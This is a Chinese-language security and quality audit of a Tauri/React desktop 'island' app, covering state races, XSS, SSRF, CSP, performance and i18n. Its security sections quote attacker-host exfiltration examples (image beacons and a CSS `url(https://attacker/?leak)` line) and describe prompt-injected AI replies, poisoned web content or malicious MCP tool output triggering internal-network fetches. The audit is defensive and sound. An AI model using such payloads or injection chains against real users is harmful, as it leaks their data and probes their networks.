  if (uiStateLocked) return;
  if (state === 'video') { if (!videoInfo || isPlaying || !videoIslandEnabled) setIdle(true); return; }
  if (!videoIslandEnabled) return;
  if (state !== 'idle' && state !== 'cli') return;
  if (timerState !== 'idle') return;
  if (isPlaying) return;
  if (!videoInfo) return;
  setVideo();
}, [uiStateLocked, state, timerState, isPlaying, videoInfo, videoIslandEnabled, setVideo, setIdle]);

// lyrics
useEffect(() => {
  if (!musicIslandEnabled) { if (state === 'lyrics' || state === 'lyricsTranslation') setIdle(true); return; }
  if (state !== 'idle') return;
  if (timerState !== 'idle') return;
  if (!isPlaying) return;
  ...
  setLyrics();
}, [state, timerState, isPlaying, ...]);
```

**同时开始播放**（同一渲染内 `isPlaying=true` 且 `videoInfo` 非空）：video effect 先执行 `setVideo()`，lyrics effect 随后用**同一份闭包里的旧 `state`（`'idle'`）**通过 `state !== 'idle'` 检查并执行 `setLyrics()` → 最终状态为 `lyrics`，**音乐优先成立**。但这是**依赖 effect 声明顺序的隐式约定**，没有任何断言或注释保证；一旦有人调整 hook 顺序或把 lyrics 桥接拆到子组件，优先级就会反转。**建议改进**：把优先级写成显式判定（例如先判断 `isPlaying` 再判断 video），或抽出 `resolveIslandTarget()` 纯函数并配测试。

**同时停止 / 快速交替**：
- 视频停止（`videoInfo → null`）且音乐未播放：`state === 'video'` 分支 → `setIdle(true)` → 下一轮 lyrics effect 看到 `state === 'idle'`，若此时 `isPlaying` 为 true 则接管 → 正确。
- **卡在 video 态的条件**：`uiStateLocked === true` 时 video effect 在第一行 `return`（`:86`），**不会**执行 `setIdle(true)`。此时若音乐开始播放，岛会停留在 `video` 态并显示视频卡片，直到 UI 锁解除（`uiStateLocked` 是依赖，解除后 effect 重跑）。**疑似缺陷**：UI 锁定期间"音乐优先于视频"规则被静默破坏。
- 另一个卡死路径：`state === 'video'` 且 `videoInfo` 仍存在、`isPlaying` 为 false、`videoIslandEnabled` 为 true → 停留 video（符合设计）。但此时若 `timerState !== 'idle'`（计时器启动），video effect 的 `state === 'video'` 分支**不检查 timerState**，计时器不会把岛从 video 拉回；而 `resolveHoverLeaveTarget` 在计时器运行时一律返回 `'idle'`（`hoverLeaveTarget.ts:48-50`）——两处判定不一致。

### 4.2 `useClaudeCliSessionStatus` 5 秒防抖 vs `useTraeIslandBridge` 自动上岛（**疑似缺陷**）

`useTraeIslandBridge.ts:80-97`：

```ts
useEffect(() => {
  const previous = prevStateRef.current;
  prevStateRef.current = state;
  const store = useIslandStore.getState();
  if (previous === 'cli' && state === 'idle' && active) { dismissedAtRef.current = latestAt; }
  if (state === 'idle' && timerIdle && active && latestAt > dismissedAtRef.current) {
    if (store.cliProvider !== 'trae') store.setCliProvider('trae');
    store.setCli(); return;
  }
  // Trae 活动结束（超过空闲阈值）后自动收起
  if (state === 'cli' && store.cliProvider === 'trae' && !active) { store.setIdle(); }
}, [state, timerIdle, active, latestAt]);
```

`useClaudeCliSessionStatus.ts:199-214`（DSH 5 秒防抖）：

```ts
if (provider === 'dsh' && tracker.initialized) {
  if (activeSessions.length > 0) { if (dshCollapseTimer) { clearTimeout(dshCollapseTimer); dshCollapseTimer = null; } }
  else if (!dshCollapseTimer) {
    dshCollapseTimer = setTimeout(() => {
      dshCollapseTimer = null;
      const store = useIslandStore.getState();
      if (store.state === 'cli' && store.cliProvider === 'dsh') { store.setIdle(); }
    }, 5000);
  }
}
```

**打架场景 A（确定存在逻辑漏洞）**：`cliProvider` 被设为 `'trae'`（例如用户手动切换、或 `useTraeIslandBridge:89` 因 Trae 活跃而设置），但 **Trae 快照此刻 `active === false`**，而 **Claude/Codex 会话仍然活跃**。此时 `useTraeIslandBridge:94-96` 命中 → `store.setIdle()` → 岛从 `cli` 掉到 `idle`。Claude 侧 `applySnapshot` 只在「新会话 / 新 SessionStart 事件 / 新授权请求」时才重新上岛（`:133-194`），**不会**因为"会话仍活跃"而拉回 → **岛停留在 idle，CLI 会话状态丢失，直到下一次事件**。

**打架场景 B**：DSH 防抖定时器在 5 秒后触发时，会重新读取 `store.cliProvider === 'dsh'` 做二次校验（`:209`），因此**不会**误收 Trae/Claude 的 CLI 态 —— 这一处防护是正确的。但反过来：DSH 活跃 → `setCli()`（`:164`），若此时 Trae 也活跃，`useTraeIslandBridge` 看到 `state === 'cli'` 且 `cliProvider === 'dsh'` → 两个条件都不满足（`active` 为 true 时不会 `setIdle`）→ **保持 dsh**。之后 DSH 结束、Trae 仍活跃 → 5s 后 `setIdle()` → 下一轮 Trae bridge 看到 `state === 'idle' && active` → `setCliProvider('trae')` + `setCli()` → **能恢复**。此路径 OK。

**建议**：给"CLI 活跃"建立单一事实源。`useTraeIslandBridge` 的收起分支应同时检查 `hasActiveSessionRef.current`（即任一 provider 活跃），而不是只看 Trae 自身的 `active`。

### 4.3 `hoverLeaveTarget.ts` 回落优先级与实际状态的一致性

```ts
export function resolveHoverLeaveTarget(store, leavingHover, cliActive = false): HoverLeaveTarget {
  const hasLyricLine = !isSongTitleMode() && ((store.syncedLyrics?.length ?? 0) > 0 || store.lyricsLoading);
  const resumeLyrics = store.isPlaying || (leavingHover && store.hoverReturnLyrics && store.isMusicPlaying);
  if (store.timerData.state !== 'idle') return 'idle';
  if (resumeLyrics && (hasLyricLine || Boolean(store.mediaInfo.title))) { ... return 'lyrics' | 'lyricsTranslation'; }
  if (cliActive) return 'cli';
  return 'idle';
}
```

- 优先级为 **计时器 > 歌词 > CLI > idle**，与 `useIslandStateBridges` 的让位判定（`timerState !== 'idle'` 时不接管）一致 —— **方向正确**。
- **不一致 1**：`cliActive` 由调用方传入。`useIslandHoverInteraction.ts:241` 传 `cliActiveRef?.current`（`useClaudeCliSessionStatus` 的聚合 ref），而 `useIslandEscapeNavigation` 的 `resolveLeaveTarget`（`useDynamicIslandCoordinator.ts:264`）同样传 `hasActiveCliSessionRef.current` —— 两处一致。但 **`useTraeIslandBridge` 的 `active` 与 `hasActiveSessionRef` 是两套判定**（前者只统计 Trae 的 `running/waiting_permission`，后者聚合 4 个 provider），当 Trae 活跃而 Claude 不活跃时，`resolveHoverLeaveTarget` 的 `cliActive` 为 true，能正确回落到 `cli`；反之 Claude 活跃、Trae 不活跃时 `useTraeIslandBridge:94` 会误 `setIdle()`（见 4.2 场景 A）。
- **不一致 2**：回落判定未考虑 `pomodoroRunning`（见 3.1）。
- **不一致 3**：`resolveHoverLeaveTarget` 未考虑 `uiStateLocked`；但 `setIdle`/`setLyrics`/`setCli` 内部都会检查 `prev.uiStateLocked`（`islandSlice.ts:79,237,318`）→ 锁定时回落被静默吞掉，岛停在展开态。行为可接受，但**调用方不知道回落失败**，也没有重试（`useIslandStateBridges` 的 lyrics effect 依赖 `uiStateLocked`，解锁后会重跑；hover 回落没有等价重试）。**建议改进**。

---

## 5. 渲染安全（XSS）

### 5.1 `react-markdown` 使用点（3 处）

| 位置 | 配置 | 评估 |
|---|---|---|
| `states/maxExpand/components/agent/components/AssistantMarkdown.tsx:63` | `remarkPlugins={[remarkGfm]}`、`components={{ pre, code, a }}`；**未设置** `allowedElements` / `disallowedElements` / `urlTransform` / `skipHtml` | 见下 |
| `states/maxExpand/components/cli/components/EventRow.tsx:50` | `<ReactMarkdown>{event.summary}</ReactMarkdown>`，无任何配置 | 见下 |
| `states/maxExpand/components/memo/components/MemoEditor.tsx:27-29` | `ReactMarkdown` + `remarkGfm` | 用户自建内容，风险最低 |

**默认防护（已验证源码）**：`node_modules/react-markdown/lib/index.js:124` 定义 `const safeProtocol = /^(https?|ircs?|mailto|xmpp)$/i`，`:320` 使用 `options.urlTransform || defaultUrlTransform`，`:421` 的 `defaultUrlTransform` 只放行上述协议，其余返回 `''`。

- **`javascript:` / `vbscript:` / `data:` 链接会被过滤** → 链接型 XSS **不可利用**。
- **原始 HTML 不会被渲染**：react-markdown v10 不再支持 `allowDangerousHtml`，未接入 `rehype-raw` 时 markdown 中的 `<script>`/`<img onerror>` 会作为**文本**输出 → HTML 注入 **不可利用**。
- **`remark-gfm` 开启**（AssistantMarkdown / MemoEditor）：GFM 只增加表格/删除线/任务列表/自动链接，**不引入 HTML 直通**，不放大攻击面。EventRow 未开 GFM，自动链接不生效。

**可利用性评估**：

| 攻击面 | 结论 | 说明 |
|---|---|---|
| `javascript:` 链接 | **不可利用** | `defaultUrlTransform` 拦截 |
| `<img onerror>` 注入 | **不可利用** | 原始 HTML 被转义为文本；React 属性转义 |
| **远程图片信标 / 隐私泄露** | **可利用（低危）** | Agent 输出或 CLI 事件摘要中的 `![](https://attacker/…)` 会渲染为真实 `<img src>`；`csp: null`（`src-tauri/tauri.conf.json:16`）下无 `img-src` 限制 → 攻击者可借此探测用户 IP、确认"消息已被阅读"、关联会话 |
| **`mailto:` 钓鱼** | **可利用（低危）** | `safeProtocol` 允许 `mailto:`；`MarkdownSiteLink.tsx:123-133` 的非 http 分支直接渲染 `<a href={props.href}>`，点击后由系统邮件客户端打开，攻击者可构造带预填正文的钓鱼邮件 |
| **SSRF（高危）** | **可利用** | 见 5.2 |
| `title` / `alt` 属性注入 | **不可利用** | React 自动转义属性值 |

**建议**：
- 为 Agent / CLI 的 Markdown 显式配置 `allowedElements`（白名单优于黑名单）与自定义 `urlTransform`（只允许 `https:`/`http:`，并拒绝内网网段）；
- 给 `<img>` 统一加 `referrerPolicy="no-referrer"` + `loading="lazy"`，或直接 `disallowedElements={['img']}`；
- 恢复 CSP（至少 `img-src 'self' data: https:`、`default-src 'self'`）。

### 5.2 AI 链接 → 原生 `netFetch` SSRF（**确定缺陷**）

```tsx
// MarkdownSiteLink.tsx:90-121
useEffect(() => {
  if (!isHttpLink) return;
  ...
  void fetchWebsiteTitle(openHref, 4500).then((title) => { ... SITE_LINK_META_CACHE.set(openHref, next); setMeta(next); })
    .catch(() => { if (!cancelled) SITE_LINK_META_CACHE.set(openHref, fallback); });
  return () => { cancelled = true; };
}, [isHttpLink, openHref]);
```

```ts
// api/site/siteMetaApi.ts:226-240
export async function fetchWebsiteTitle(url: string, timeoutMs = 8000): Promise<string> {
  try {
    const resp = await window.api.netFetch(url, { method: 'GET', timeoutMs, headers: { Accept: 'text/html,…' } });
    if (!resp.ok || !resp.body) return '';
    return parseHtmlTitle(resp.body);
  } catch { return ''; }
}
```

**攻击链**：AI 回复（可能来自被污染的网页内容、恶意 MCP 工具返回、提示注入）包含 `http://127.0.0.1:PORT/` 或 `http://192.168.x.x/` 链接 → `MarkdownSiteLink` 渲染时自动调用 `window.api.netFetch`（**原生 HTTP，不受浏览器 CORS 约束**）→ 渲染进程成为内网探测代理。同理 `getWebsitePreferredFaviconUrl`（`siteMetaApi.ts:135-171`）也会 `netFetch` 目标站点。

**配套问题**：`SITE_LINK_META_CACHE`（`MarkdownSiteLink.tsx:40`）是模块级 `Map`，**无上限、无淘汰** → 每个不同链接永久占用内存（hostname + title + iconUrl 字符串）。**建议改进**：加 LRU 上限（如 200 条）。

**建议**：
- `fetchWebsiteTitle` 前做**私网地址拦截**（拒绝 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`::1`、`localhost`、`.local`）；
- 或改为"用户点击后才抓取标题"，避免被动请求；
- `netFetch` 的 Rust 侧增加目标地址校验（`src-tauri` 侧统一拦截）。

### 5.3 `dompurify` 使用点（2 处）

```tsx
// states/announcement/components/AnnouncementBody.tsx:75
<div ref={bodyRef} className="announcement-body" onClick={handleBodyClick}
     dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(announcement.contentHtml) }} />
```

```ts
// states/announcement/hooks/useAnnouncementToc.ts:33-41
function extractHeadings(html: string): TocHeading[] {
  const container = document.createElement('div');
  container.innerHTML = DOMPurify.sanitize(html);
  const headings = container.querySelectorAll('h1, h2, h3');
  ...
}
```

- **无 `ALLOWED_TAGS` / `ALLOWED_ATTR` 白名单**，使用 DOMPurify 默认配置。默认配置会移除 `<script>`、`on*` 事件属性与 `javascript:` URL，因此**经典 XSS 不可利用**。
- **但默认配置允许 `<style>`、`style` 属性、`<form>`/`<input>`/`<button>`、`<img>`、`<a>`**。公告内容来自远端 API（`api/announcement/announcementApi`），在 `csp: null` 下：
  - **CSS 注入 / 数据外带**（低危）：`<style>` 中的 `background: url(https://attacker/?leak)` 可发起请求；CSS 可覆盖公告面板布局做**视觉欺骗**（伪造"系统提示"）。
  - **钓鱼表单**（低危）：在公告正文内渲染 `<form>` 收集输入。
- `handleBodyClick`（`AnnouncementBody.tsx:62-69`）把点击的 `a.href` 交给 `window.api.clipboardOpenUrl`，Rust 侧 `src-tauri/src/commands/lifecycle.rs:94-103` 强制校验 `https://` / `http://` 前缀 → **外部打开被正确限制，无 `file:` / `javascript:` 绕过**。
- `useAnnouncementToc` 在**离屏容器**上 `innerHTML`（`:35`）后仅 `querySelectorAll` + `textContent`，不挂载到文档 → 无执行风险。

**建议**：显式配置白名单，例如
```ts
DOMPurify.sanitize(html, {
  ALLOWED_TAGS: ['p','br','strong','em','code','pre','a','ul','ol','li','h1','h2','h3','h4','blockquote','img','table','thead','tbody','tr','th','td','span','div'],
  ALLOWED_ATTR: ['href','src','alt','title','class','colspan','rowspan'],
  ALLOW_DATA_ATTR: false,
  FORBID_TAGS: ['style','form','input','button','iframe','object','embed','svg','math'],
  FORBID_ATTR: ['style','srcset','formaction'],
})
```
并对 `href`/`src` 追加 `https:` 前缀校验。

### 5.4 KaTeX / `react-katex`

- **`react-katex` 在 `src/` 中零引用**（仅 `package.json:102` 声明依赖 + `@types/react-katex`）。`katex` 直接被两处使用：
- `calculator/components/FormulaExpression.tsx:39-46`：

  ```ts
  function renderKatex(tex: string): string {
    return katex.renderToString(tex, { displayMode: true, strict: 'ignore', throwOnError: false,
      trust: ({ command }) => command === '\\htmlData' });
  }
  ```

  - `trust` **只放行 `\htmlData`**，因此 `\href{javascript:…}`、`\url{}`、`\includegraphics`、`\htmlClass` 等**全部被拦截**（渲染为错误文本）→ **LaTeX 注入不可利用**。
  - `\htmlData` 的属性名由 `formulaKatexCompiler.withAnchor`（`utils/formulaKatexCompiler.ts:201-205`）生成，值为**自增数字 id**（`String(this.nextAnchorId++)`），**不存在用户可控字符串拼接**；正文经 `escapeText` 转义（`:195`）→ **无法从 `\htmlData{…}{…}` 逃逸**。
  - 输出经 `dangerouslySetInnerHTML`（`FormulaExpression.tsx:135`）注入，但内容是 KaTeX 自己生成的 DOM（无脚本路径）。
- `calculator/components/HistoryMath.tsx:36-43`：`trust: false` + `throwOnError: true` + 失败回退原文 → **安全**。
- `calculator/components/CalculatorTab.tsx:80`：`dangerouslySetInnerHTML={{ __html: BUTTON_MATH.get(button.alt)! }}`，来源为**模块级静态常量表** → **安全**（需确认该 Map 无外部写入；按键 `alt` 来自静态配置）。

### 5.5 `dangerouslySetInnerHTML` 全仓清单

| 位置 | 输入来源 | 评估 |
|---|---|---|
| `states/announcement/components/AnnouncementBody.tsx:75` | 远端公告 `contentHtml`，经 `DOMPurify.sanitize` 默认配置 | 见 5.3（无 XSS，有 CSS/钓鱼面） |
| `states/maxExpand/components/calculator/components/FormulaExpression.tsx:135` | `katex.renderToString`，`trust` 仅 `\htmlData`，id 为数字 | **安全** |
| `states/maxExpand/components/calculator/components/HistoryMath.tsx:42` | `katex.renderToString`，`trust: false` | **安全** |
| `states/maxExpand/components/calculator/components/CalculatorTab.tsx:80` | 静态常量 `BUTTON_MATH` | **安全** |
| `states/announcement/hooks/useAnnouncementToc.ts:35` | `innerHTML`（非 React），离屏容器 + DOMPurify | **安全** |

**未发现** `t()` 结果进入 `__html` 的位置（已用 `__html:\s*t\(` 全仓搜索，零命中）。因此 `i18n` 的 `interpolation.escapeValue: false`（`i18n/index.ts:125`）在当前代码中**不构成 XSS**（React 文本节点与属性均自动转义）；但这是一个**脆弱前提** —— 一旦有人把 `t()` 结果拼进 `innerHTML` 或 `href`，就会立刻变成漏洞。**建议改进**：改为 `escapeValue: true`（对 React 渲染无害），或加 lint 规则禁止 `t()` 进入 `__html`/`href`。

### 5.6 不可信外部数据在 UI 中的转义

| 数据 | 渲染位置 | 转义方式 | 评估 |
|---|---|---|---|
| **歌词文本** | `states/lyrics/*`、`styles/lyrics/lyrics.css:87-95` | React 文本节点 | **安全**；CSS 有 `overflow:hidden` + `text-overflow: ellipsis`（`:91-93`），溢出走 `.scroll-text` 滚动（`:124-140`） |
| **壁纸/视频标题** | `styles/video/video-state.css:65-89` | React 文本节点 | **安全**；`.video-state-title-wrap` 有 `overflow:hidden; white-space:nowrap`（`:68-69`），长标题走 marquee 动画 |
| **邮件正文/主题** | `NotificationContent.tsx:452`（`displayBody`）、`useMailVerificationCodeWatcher.ts:151`（`item.subject`） | React 文本节点 | **安全**（未进 innerHTML） |
| **Agent 输出** | `AssistantMarkdown` | react-markdown（见 5.1） | 链接/HTML 已过滤；**远程图片信标 + SSRF 可利用** |
| **CLI 事件摘要 / 工具名 / 输入预览** | `EventRow.tsx:50,77,111,119` | React 文本节点 / `<pre>` / `<code>` | **安全**；但摘要走 Markdown → 远程图片信标可利用 |
| **文件名 / 路径** | `localFileSearch/components/LocalFileSearchResults.tsx:45` | React 文本节点 | **安全** |
| **进程名 / 窗口标题** | 通过 IPC 进入 store 后由 React 文本渲染 | React 文本节点 | **安全** |
| **IM 消息行** | `useIslandNotificationSubscriptions.ts:100-111` → `body` | React 文本节点 | **安全** |
| **favicon URL** | `NotificationContent.tsx:426-439` `<img src={resolvedDisplayIcon}>` | React 属性转义 | **安全**（无脚本执行），但**会向任意第三方域名发请求**（`getWebsiteFaviconUrls` 还包含 `icons.duckduckgo.com` / `www.google.com`）→ 隐私面：剪贴板里的 URL 会泄露给 Google/DuckDuckGo + 目标站点 |
| **背景媒体 URL** | `useIslandBackgroundMediaController.ts:80` `el.style.backgroundImage = \`url(${previewUrl})\`` | CSS 属性赋值 | **安全**：单属性赋值由 CSS 解析器整体校验，无法逃逸注入其它声明；`javascript:` 在 CSS `url()` 中不执行 |
| **样式类名拼接** | `NotificationContent.tsx:417-419`（`imBrandClass`）、`EventRow.tsx:68` | 值来自**枚举/常量比较**，非外部数据 | **安全** |

**`csp: null` 的风险放大**（`src-tauri/tauri.conf.json:15-17`）：

```json
"security": { "csp": null }
```

- 无 `img-src` / `connect-src` / `style-src` 限制 → 5.1/5.2/5.3 中的所有"低危"网络面（远程图片信标、SSRF、CSS 外带）都**没有第二道防线**；
- 无 `script-src` → 一旦未来引入任何 `innerHTML` 拼接或第三方库漏洞，脚本执行**不会被 CSP 拦截**；
- **建议**：至少配置 `default-src 'self'; img-src 'self' data: https:; style-src 'self' 'unsafe-inline'; connect-src 'self' ipc: http://ipc.localhost`（需与 Tauri IPC 兼容），这是本次审计中**收益最高的安全加固项**。

---

## 6. 重渲染性能

### 6.1 大列表虚拟化

| 列表 | 是否虚拟化 | 数据量上限 | 评估 |
|---|---|---|---|
| `clipBoardHistory` | 否 | **有上限**：`DEFAULT_HISTORY_LIMIT = 10`，读取时 `Math.max(1, Math.min(50, …))`（`hooks/useClipboardHistoryItems.ts:74-76`），`sanitizeHistory` 内 `.slice(0, historyLimit)`（`utils/clipboardHistoryUtils.ts:90`） | **可接受**（≤50 行） |
| `localFileSearch` | 否 | **有上限**：`resultLimit` 默认 `120`（`hooks/useLocalFileSearch.ts:42`），由用户配置并传给原生（`:124`）。**未在渲染层 clamp**（`LocalFileSearchConfigPanel` 有校验，但 hook 本身不夹紧） | **建议改进**：hook 内 `Math.max(1, Math.min(500, resultLimit))` 兜底 |
| `todo` | 否 | **无上限**（`hooks/useTodos.ts` 读取 store 全量，`:63`） | **建议改进**：上千条待办时 DOM 节点线性增长；建议分页或虚拟化 |
| `album` | **是**（自研虚拟网格，见 `utils/albumVirtualGrid` 测试 `hooks/test/albumVirtualGrid.test.ts:42` 用 5000+ 条夹具） | — | **良好** |
| `stock` | 否（K 线图交给 Highcharts） | 见 6.2 | — |
| Agent 聊天消息 | **是**（自研 `components/virtualChatMessages.tsx`，含 `followFrame` / `measureFrame` rAF 管理） | — | **良好** |
| CLI 事件流 | 否 | 由原生侧快照决定 | **建议改进**：长时间运行后事件卡片累积，需确认原生侧有上限 |

### 6.2 `highcharts` / `tesseract.js` / `qrcode.react`

- **`highcharts`**：仅 `states/maxExpand/components/stock/components/StockKlineChart.tsx:56` 使用 `<HighchartsReact highcharts={Highcharts} constructorType="stockChart" options={options} />`，数据范围由 `hooks/useKlineRange.ts` 控制。**建议改进**：确认 K 线数据点数上限（Highcharts 在 >10k 点时 SVG 渲染会明显卡顿），并确认组件卸载时 `chart.destroy()`（`highcharts-react-official` 默认在 `componentWillUnmount` 销毁，需确认未被 `options` 变更绕过）。
- **`tesseract.js`**：`package.json:107` 声明依赖（且 `allowScripts` 中放行了它的安装脚本），但 **`src/`、`cli/`、`web/` 全仓零引用**（已用 Grep 确认，仅命中 `package.json` / `package-lock.json`）。**建议改进**：移除该死依赖 —— 它体积大、带安装脚本、会引入 worker/WASM 资源，属于不必要的供应链面。
- **`qrcode.react`**：`states/musicProvidersLogin/components/MusicProvidersLoginContent.tsx:71` 使用 `<QRCodeSVG>`，输入为登录 URL（服务端下发）→ 纯 SVG 渲染，无脚本路径。**安全**。

### 6.3 Zustand selector 精确性

- **主窗口**：`DynamicIsland.tsx:49` 使用 `useIslandStore(useShallow(selectDynamicIslandState))` —— **正确**。`selectDynamicIslandState.ts:27-68` 返回新对象但由 `useShallow` 做浅比较，且**刻意不包含 `currentPositionMs`**（注释 `:23` 说明"高频进度由歌词组件单独订阅"）→ 15Hz 进度更新不会引起整岛重渲染。**良好**。
- `useIslandStateBridges.ts:67-70` 的 selector 返回**布尔值**（依赖 `currentPositionMs`），zustand 默认 `Object.is` 比较 → 只在布尔翻转时重渲染；selector 本身每 15Hz 执行一次 `isCurrentLyricIdenticalToTranslation`（字符串比较），开销可接受。
- `useIslandStateBridges.ts:73-84` 的 4 个 selector 均返回原始值/稳定 action 引用 → **精确**。
- `NotificationContent.tsx:64-72` 使用 `useShallow` 取 7 个 action → **精确**。
- **需要注意**：`selectDynamicIslandState` 包含 `weather`（`weatherSlice` 整体对象）、`timerData`（每秒新对象）、`notification`。倒计时运行期间整岛每秒重渲染一次 —— 这是显示需求决定的，但 `weather` 若也是每次刷新都换新对象，会叠加无谓重渲染。**建议改进**：`weather` 拆成细粒度 selector（温度/图标/描述）。

### 6.4 其它性能观察

- `useIslandHoverInteraction.ts:130,148`：每 **50ms** 调用一次 `isMouseInWindow()`（原生 IPC），即 **20 次/秒**；且 effect 依赖 `state`（`:263`），每次状态切换都会 `aborted = true` 重建轮询。**建议改进**：改用原生 `mouseenter/mouseleave` 或 `window:get-mouse-window-state` 事件推送，或把轮询间隔提到 100–150ms 并在 `document.hidden` 时暂停。
- `useIslandEscapeNavigation.ts:113` 的依赖含 `resolveLeaveTarget`，而调用方 `useDynamicIslandCoordinator.ts:264` 传入的是**内联箭头函数** → 每次渲染 identity 变化 → `keydown` 监听每次渲染重建。**建议改进**：`useCallback` 包裹或用 ref。
- `useIslandNowPlayingSync.ts:447`：每次 now-playing 广播都执行 `JSON.stringify([source, title, artist, album])` 做换歌判定；高频广播下有分配开销。**建议改进**：改为逐字段比较。
- `EventRow.tsx:49-50` 已用 `useMemo` 缓存 Markdown 解析结果（注释说明 IPC 会为每次快照复制事件对象）→ **良好**。
- `AssistantMarkdown.tsx:61` 使用 `memo` + 模块级 `MARKDOWN_COMPONENTS` / `MARKDOWN_REMARK_PLUGINS` 常量（`:35,38`）→ **良好**。

---

## 7. i18n 运行时

### 7.1 配置审计（`src/renderer/i18n/index.ts:104-131`）

```ts
i18n.use(initReactI18next).init({
  resources: { 'zh-CN': { translation: zhCN }, 'en-US': { translation: enUS }, 'zh-TW': { translation: zhTW }, 'ja-JP': { translation: jaJP } },
  lng: getInitialLanguage(),
  fallbackLng: 'zh-CN',
  returnEmptyString: true,
  interpolation: { escapeValue: false },
  react: { useSuspense: false },
}).catch(() => {});
```

| 项 | 评估 |
|---|---|
| `fallbackLng: 'zh-CN'` | **合理**：缺失 key 回退到中文。但**缺失 key 的行为依赖 `returnEmptyString`**（见下） |
| `returnEmptyString: true` | **建议改进**：该选项让"翻译值为空字符串"时**直接返回空串而不回退到 key 或 fallback 语言**。若某个 locale 文件里某键被误写为 `""`，UI 会渲染为**完全空白**（无 key 提示、无中文回退），排查成本高。类型声明里已注明"保留词条中有意留空的显示文本"（`:38-39`），说明是有意为之；**建议**在 `scripts/check-i18n-completeness.ts` 中增加"空值词条必须显式白名单"的校验 |
| `interpolation.escapeValue: false` | React 文本节点自动转义，当前**无 XSS 风险**；但属于脆弱前提（见 5.5）。**建议**改为 `true` |
| `react.useSuspense: false` | 合理（资源同步内联，无异步加载） |
| 语言检测 | `normalizeLanguage`（`:48-55`）覆盖 `zh-Hant/zh-HK/zh-MO → zh-TW`、`en-* → en-US`、`ja-* → ja-JP`，未知一律 `zh-CN`；`getStoredLanguage` 有 try/catch（`:57-69`）→ **健壮** |
| `setLanguage`（`:89-102`） | `localStorage.setItem` 与 `storeWrite` 各自 try/catch → 存储失败不影响切换。**良好** |
| `onSettingsChanged`（`:133-138`） | 模块级订阅，永不退订（单例，可接受）；`value` 经 `normalizeLanguage` 归一化 → **安全** |

### 7.2 长文案溢出：四语言长度差异与截断处理

**已做截断处理的位置（已验证 CSS）**：

| 元素 | CSS 位置 | 处理 |
|---|---|---|
| 歌词当前行 | `styles/lyrics/lyrics.css:87-95` | `white-space:nowrap; overflow:hidden; text-overflow:ellipsis` |
| 歌词翻译行 | `lyrics.css:77-85` | 同上 |
| 歌词溢出滚动 | `lyrics.css:124-140` | `.scroll-text` + `.is-overflowing`（`text-overflow: clip` + transform 滚动） |
| 视频标题 | `styles/video/video-state.css:65-89` | 外层 `overflow:hidden; white-space:nowrap`，标题走 `videoStateMarquee` 滚动动画 |
| CLI 态文本 | `styles/cli/cli-state.css:105-106, 125-126, 154-155, 249-250` | 4 处 `text-overflow: ellipsis` + `nowrap` |
| 通知标题/正文 | `styles/notification/notification.css`（`notification-body--single-line` 用于剪贴板单行） | 有单行变体；**需确认非剪贴板类型的多行正文是否有限高** |
| 公告目录项 | `styles/announcement/announcement.css:152-154, 253-254, 531-532, 725-727` | `ellipsis` + `nowrap` |
| Agent 语音输入 | `styles/agentVoiceInput/agentVoiceInput.css:94-96, 103` | `ellipsis` + `nowrap` |

**风险点**：

1. **`.video-state-title` 自身没有 `text-overflow`**（`video-state.css:73-78`），依赖外层 `.video-state-title-wrap` 的 `overflow:hidden`（`:68`）。若 marquee 未启用（`--marquee-dist` / `--marquee-dur` 由 JS 计算），长标题会被**硬裁剪且无省略号**。日文/英文标题通常比中文长 1.5–2 倍，500×42 的胶囊里这是高频场景。**建议改进**：给 `.video-state-title` 补 `text-overflow: ellipsis` 作为 marquee 未启用时的兜底。
2. **`cli-state.css:179` 只有 `white-space: nowrap` 没有 `text-overflow`**（同文件其它 4 处都有）→ 该元素在长文案下会**溢出或被父级硬裁**。**建议改进**：补 `overflow:hidden; text-overflow:ellipsis`。
3. **`styles/agent/agent.css:59`、`styles/hover/weather-tab.css:31,115`、`styles/hover/timer.css:32,277`、`styles/hover/lrc.css:38,112,129,260,358`、`styles/shell/shell.css:349`、`styles/expanded/modules/expanded-performance-monitor.css:145`、`styles/guide/smtc.css:130-156` 等处只有 `white-space: nowrap`**（无 `text-overflow`）。这些是否溢出取决于父容器是否有 `overflow:hidden`，需逐一确认。**建议改进**：统一加 `overflow:hidden; text-overflow:ellipsis` 或改为 `line-clamp`。
4. **按钮文案**：`NotificationContent` 中大量按钮（"关闭并继续检查更新"、"自行配置更新源"、"切换到灵动岛"）在 500×88 的通知卡片里横向排列，英文/日文会显著变长。已确认按钮容器为 flex，但**未见 `flex-wrap` / `min-width:0` / 截断**处理。**疑似缺陷**：英文/日文下通知操作区可能挤压或溢出。**建议**：为按钮加 `white-space:nowrap` + 容器 `flex-wrap: wrap`，或为长文案语言缩短译名。

---

## 8. 建议新增的 Vitest 用例清单

> 放置路径遵循现有约定（`vitest.config.mts:57` → `src/renderer/**/*.test.{ts,tsx}`；hook 测试放在同级 `test/` 目录）。运行命令：`npm run test:renderer`。

### 8.1 事件风暴与泄漏

| # | 用例名 | 断言目标 | 放置路径 |
|---|---|---|---|
| 1 | `notification storm keeps a single island state and one native resize per burst` | 连续 100 次 `setNotification`（同 type/body）后：`window.api.expandWindowNotification` 调用次数 ≤ 1（或 ≤ 节流阈值），`state` 仍为 `'notification'`，`playNotificationSoundOnce` 调用 ≤ 1 | `src/renderer/store/slices/test/notificationSliceStorm.test.ts`（新建） |
| 2 | `notification dedupes identical payloads within the dedupe window` | 同 `type`+`body` 在 3s 内重复推送只上岛一次；不同 body 必须上岛 | `src/renderer/store/slices/test/notificationSliceStorm.test.ts` |
| 3 | `notification queue never exceeds its cap` | 入队 1000 条后 `notificationQueue.length <= CAP` 且最早条目被丢弃 | `src/renderer/store/slices/test/notificationSliceQueue.test.ts`（新建） |
| 4 | `snooze timer is cleared on unmount` | 触发 `handleSnooze(5)` 后卸载 `NotificationContent`，`vi.getTimerCount() === 0`，且推进 5 分钟不再调用 `setNotification` | `src/renderer/components/states/notification/test/notificationSnoozeCleanup.test.tsx`（新建） |
| 5 | `every IPC subscription in useIslandNotificationSubscriptions is released on unmount` | 挂载后卸载，`window.api.onXxx` 返回的每个退订函数均被调用恰好 1 次；`desktop.on` 的内部 Set 全部清空 | `src/renderer/components/hooks/test/useIslandNotificationSubscriptions.test.ts`（扩展现有） |
